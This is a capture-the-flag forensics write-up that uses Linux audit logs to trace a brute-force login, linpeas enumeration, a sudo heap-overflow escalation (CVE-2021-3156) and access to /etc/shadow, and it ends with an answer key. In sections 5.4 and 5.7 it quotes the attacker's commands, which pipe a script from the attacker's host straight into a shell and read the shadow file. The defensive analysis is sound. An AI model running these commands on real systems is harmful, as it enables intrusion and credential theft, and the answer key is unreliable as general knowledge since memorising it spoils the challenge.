# Paranoid



## 1. Challenge Information



| Field | Details |

|---|---|

| Challenge | Paranoid |

| Category | Linux Forensics |

| Focus | Linux Audit Logs, Brute-Force Detection, Privilege Escalation |

| Tools | `auditd`, `aureport`, `ausearch`, `grep`, `file` |

| Completion Date | 21 September 2026 |



## 2. Overview



This investigation examines Linux audit logs to reconstruct a security incident involving unauthorized access, system enumeration, privilege escalation, and sensitive-data access.



The analysis focuses on authentication events, executed commands, process activity, and indicators associated with privilege escalation.



The investigation combines structured audit reporting, targeted log searches, and vulnerability research to establish the sequence of recorded attacker activity.



## 3. Tools Used



| Tool | Purpose |

|---|---|

| `file` | Identifies the audit log file type |

| `wc` | Counts the number of log entries |

| `aureport` | Generates structured reports from Linux audit records |

| `ausearch` | Searches audit events by message type and other criteria |

| `grep` | Filters relevant records using keywords and patterns |

| `head` | Displays the first lines of command output |

| NIST CVE Database | Provides vulnerability descriptions and technical context |



## 4. Investigation Objectives



The investigation addresses the following questions:



1\. Identify the compromised account.

2\. Determine the initial access attack type.

3\. Identify the attacker's IP address.

4\. Determine the system enumeration tool.

5\. Identify the binary and PID associated with root access.

6\. Identify the exploited CVE.

7\. Determine the vulnerability type.

8\. Identify the sensitive file targeted after root access.



## 5. Investigation Methodology



### 5.1. Audit Log Identification



The initial step was to identify the audit log file and determine its size.



```bash

cd ~/Downloads

file audit.log

wc -l audit.log

```



The `file` command identifies the format of the evidence, while `wc -l` provides the total number of lines for an initial assessment of the available records.



### 5.2. Authentication Analysis



Authentication activity was examined using structured audit reports and targeted searches.



```bash

aureport --auth -if audit.log | head -20

grep -i "USER_LOGIN" audit.log | head -20

```



The recorded analysis identified repeated authentication failures involving the account `btlo`.



The notes record 87 failed login attempts within a short period, indicating automated password-guessing activity.



### 5.3. Source IP Identification



Authentication records were examined to identify the source associated with the failed login attempts.



```bash

aureport --auth -if audit.log | head -20

grep -i "hostname" audit.log | head -10

```



The recorded source address was `192.168.4.155`.



### 5.4. System Enumeration Analysis



Terminal activity was examined to identify commands executed during the intrusion.



```bash

aureport --tty -if audit.log

ausearch --message EXECVE --interpret -if audit.log | grep -iE "wget|curl|linpeas"

```



The recorded command was:



```bash

wget -O - http://192.168.4.155:8000/linpeas.sh | sh

```



This command downloads and executes the `linpeas.sh` enumeration script directly through a shell pipeline.



The identified enumeration tool was `linpeas`.



### 5.5. Process and Binary Analysis



Process-related audit records were searched for the suspicious executable.



```bash

aureport -p -if audit.log | grep -i "evil"

ausearch --message EXECVE --interpret -if audit.log | grep -i "evil"

```



The recorded process information was:



| Attribute | Value |

|---|---|

| Binary | `evil` |

| Executable path | `/home/btlo/evil/evil` |

| PID | `829992` |



These values represent findings documented during the challenge analysis.



### 5.6. Vulnerability Identification



The investigation notes associate the privilege-escalation stage with `CVE-2021-3156`, a vulnerability affecting `sudo`.



The vulnerability is known as a heap-based buffer overflow.



The CVE identification and vulnerability classification were established through external vulnerability research rather than a direct audit-log field.



### 5.7. Sensitive File Access



Terminal activity was searched for references to the Linux shadow password file.



```bash

aureport --tty -if audit.log | grep -i "shadow"

grep -i "shadow" audit.log

```



The recorded command was:



```bash

cat /etc/shadow

```



The file `/etc/shadow` contains password-hash information and is a sensitive target in Linux environments.



The command indicates an attempt to read the file. The available notes do not independently establish successful exfiltration.



## 6. Questions and Answers



| # | Question | Recorded Answer |

|---:|---|---|

| 1 | What account was compromised? | `btlo` |

| 2 | What attack type was used to gain initial access? | `brute force` |

| 3 | What is the attacker's IP address? | `192.168.4.155` |

| 4 | What tool was used to perform system enumeration? | `linpeas` |

| 5 | What is the name of the binary and PID used to gain root? | `evil`, PID `829992` |

| 6 | What CVE was exploited to gain root access? | `CVE-2021-3156` |

| 7 | What type of vulnerability is this? | `Heap-Based Buffer Overflow` |

| 8 | What file was exfiltrated once root was gained? | `/etc/shadow` |



## 7. Technical Findings



### 7.1. Initial Access



The repeated failed authentication attempts involving the `btlo` account, together with the recorded count of 87 failures, indicate a brute-force attack pattern.



The source IP associated with the activity was:



```text

192.168.4.155

```



### 7.2. System Enumeration



The recorded execution of `linpeas.sh` indicates that the attacker performed Linux system enumeration.



The command retrieved the script from an HTTP server hosted at the identified source IP and piped it directly into the shell.



### 7.3. Privilege Escalation



The investigation notes identify the executable `evil`, located at:



```text

/home/btlo/evil/evil

```



The associated PID was `829992`.



The recorded vulnerability association is `CVE-2021-3156`, a `sudo` heap-based buffer overflow vulnerability.



The audit-log evidence and the CVE research should be treated as separate evidence sources. The available notes do not contain the complete exploit trace needed to independently verify the exact exploitation mechanism.



### 7.4. Sensitive Data Targeting



The command:



```bash

cat /etc/shadow

```



indicates access to a sensitive authentication file.



Although the challenge records `/etc/shadow` as the answer to the final question, the command alone does not establish that the file was successfully transferred outside the system.



## 8. Investigation Flow



The following diagram summarizes the recorded incident sequence and the analytical steps used to reconstruct it.



```mermaid

flowchart TD

    A["Linux Audit Log: audit.log"] --> B["Authentication Analysis"]

    B --> C["Compromised Account: btlo"]

    B --> D["87 Failed Login Attempts"]

    D --> E["Brute-Force Activity"]

    E --> F["Source IP: 192.168.4.155"]

    F --> G["System Enumeration"]

    G --> H["linpeas.sh Execution"]

    H --> I["Suspicious Binary: evil"]

    I --> J["Recorded PID: 829992"]

    J --> K["CVE-2021-3156 Research"]

    K --> L["Heap-Based Buffer Overflow"]

    L --> M["Sensitive File Access"]

    M --> N["/etc/shadow"]

    N --> O["Investigation Findings"]

```



## 9. Key Lessons Learned



- `aureport --auth` provides a structured view of authentication activity and helps identify repeated login failures.

- `aureport --failed` can be used to review failed events.

- `aureport --tty` helps reconstruct commands entered through terminal sessions.

- `aureport -p` provides process-related information useful for identifying suspicious executables and PIDs.

- `ausearch --message EXECVE` supports targeted searches for executed commands.

- Combining authentication, terminal, and process records provides a stronger incident timeline than relying on a single event type.

- CVE research helps explain the technical characteristics of a vulnerability but should be correlated with host evidence before attributing exploitation.

- Access to `/etc/shadow` represents a significant security concern because the file contains password hashes.



## 10. Neutral Analysis Approach



The investigation used neutral command-line queries to examine the available evidence before interpreting suspicious activity.



| Approach | Example | Purpose |

|---|---|---|

| Authentication reporting | `aureport --auth -if audit.log` | Review login activity |

| Failed-event reporting | `aureport --failed -if audit.log` | Identify failed operations |

| Terminal reporting | `aureport --tty -if audit.log` | Reconstruct terminal activity |

| Process reporting | `aureport -p -if audit.log` | Review process information |

| Event searching | `ausearch --message EXECVE --interpret -if audit.log` | Locate executed commands |

| Keyword filtering | `grep -i "shadow" audit.log` | Locate references to sensitive files |

| Vulnerability research | NIST CVE Database | Understand vulnerability characteristics |



This approach prioritizes evidence discovery and correlation rather than assuming malicious activity before examining the available records.



## 11. Conclusion



The recorded findings describe a Linux security incident involving repeated authentication failures against the `btlo` account, system enumeration using `linpeas`, suspicious executable activity associated with `evil`, and access to the sensitive `/etc/shadow` file.



The investigation notes associate the privilege-escalation stage with `CVE-2021-3156`, a heap-based buffer overflow vulnerability affecting `sudo`.



The case demonstrates the value of Linux audit reporting, command execution analysis, process correlation, and vulnerability research during incident reconstruction.



The conclusions are based on the recorded investigation findings. Independent verification of the original audit events and successful data exfiltration would require examination of the underlying evidence.

